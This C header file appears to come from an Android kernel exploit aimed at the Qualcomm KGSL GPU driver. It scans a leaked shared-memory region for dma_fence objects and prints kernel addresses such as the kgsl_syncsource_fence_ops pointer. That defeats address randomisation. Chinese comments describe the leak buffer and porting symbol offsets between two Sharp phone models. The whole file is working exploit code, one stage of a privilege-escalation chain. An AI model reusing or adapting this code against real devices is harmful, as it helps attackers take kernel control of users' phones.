#ifndef DMA_SEARCH_H
#define DMA_SEARCH_H

#include <unistd.h>
#include <stdlib.h>

#define OBJECT_SIZE 128

#define STRIDE (OBJECT_SIZE/8)

struct dma_info {
  uint64_t ops;
  uint64_t cb_list;
  uint64_t spinlock;
  uint64_t context;
};

enum dma_search_type {
  KERNEL_4,
  KERNEL_5
};

int try_match_object_54(uint64_t* obj, struct dma_info* out) {
  //No ops
  if (obj[1] == 0) return 0;
  //cb_list not initialized
  if (obj[2] != obj[3]) return 0;
  //no cb_list
  if (obj[2] == 0 || obj[3] == 0) return 0;
  if (out->ops == 0) {
    out->ops = obj[1];
    out->cb_list = obj[2];
    out->context = obj[4];
    return 1;
  }
  if (out->ops != obj[1]) {
    printf("out->ops %lx obj[1] %lx\n", out->ops, obj[1]);
    return 0;
  }
  return 1;
}

int try_match_object_414(uint64_t* obj, struct dma_info* out) {
  //No ops
  if (obj[1] == 0) return 0;
  //rcu not zero
  if (obj[2] != 0 || obj[3] != 0) return 0;
  //cb_list not initialized
  if (obj[4] != obj[5]) return 0;
  //no cb_list
  if (obj[4] == 0 || obj[5] == 0) return 0;
  //no spinlock
  if (obj[6] == 0) return 0;
  if (out->ops == 0) {
    out->ops = obj[1];
    out->cb_list = obj[4];
    out->spinlock = obj[6];
    out->context = obj[7];
    return 1;
  }
  if (out->ops != obj[1]) {
    printf("out->ops %lx obj[1] %lx\n", out->ops, obj[1]);
    return 0;
  }
  if (out->spinlock != obj[6]) {
    printf("out->spinlock %lx obj[6] %lx\n", out->spinlock, obj[6]);
    return 0;
  }
  return 1;
};

int dma_search(uint64_t* region, size_t len, enum dma_search_type type) {
  if (len % OBJECT_SIZE != 0) err(1, "len is not divisible by object size\n");
  struct dma_info info = {0};
  int match = 0;
  /* 记录第一个命中的对象下标，用于后续 dump 完整内容（第二锚点验证） */
  uint64_t *first_hit = NULL;
  uint64_t *first_region = region;
  for (int i = 0; i < len; i+= STRIDE) {
      if (type == KERNEL_4) {
        int m = try_match_object_414(region + i, &info);
        if (m && !first_hit) first_hit = region + i;
        match += m;
      } else if (type == KERNEL_5){
        int m = try_match_object_54(region + i, &info);
        if (m && !first_hit) first_hit = region + i;
        match += m;
      } else {
        err(1, "unknown kernel branch\n");
      }
  }
  if (match > 3) {
    printf("found dma fence object:\n");
    printf("kgsl_syncsource_fence_ops address: %lx\n", info.ops);
    printf("object address: %lx\n", info.cb_list);

    /* ------------------------------------------------------------------
     * 第二锚点验证数据：把命中对象的完整 0x80 字节按 8 字节逐项打印。
     * 泄漏区就是 mmap 出来的 shared_mem_buf+0x1000，CPU 可直接读。
     * 目的：确认 struct dma_fence 的字段布局，并拿到除 ops 之外的
     *       第二个内核指针（cb_list / spinlock / context），
     *       用于独立验算 808SH->SH-04L 的符号表 delta。
     * ------------------------------------------------------------------ */
    if (getenv("DUMP_OBJECT")) {
      printf("--- object dump (first hit, 0x%x bytes) ---\n", OBJECT_SIZE);
      for (int k = 0; k < OBJECT_SIZE / 8; k++) {
        printf("  obj[%2d] @+%02x = %016lx\n", k, k * 8,
               (unsigned long)first_hit[k]);
      }
      printf("--- end object dump ---\n");
    }
    if (getenv("DUMP_REGION")) {
      printf("--- region dump (vendor_id/class filter: kernel-looking ptrs) ---\n");
      for (size_t k = 0; k < len; k++) {
        uint64_t v = first_region[k];
        if (v >= 0xffffff8000000000ULL) {
          printf("  region[%4zu] @+%04zx = %016lx\n", k, k * 8,
                 (unsigned long)v);
        }
      }
      printf("--- end region dump ---\n");
    }
    return 1;
  }
  return -1;  
};

#endif
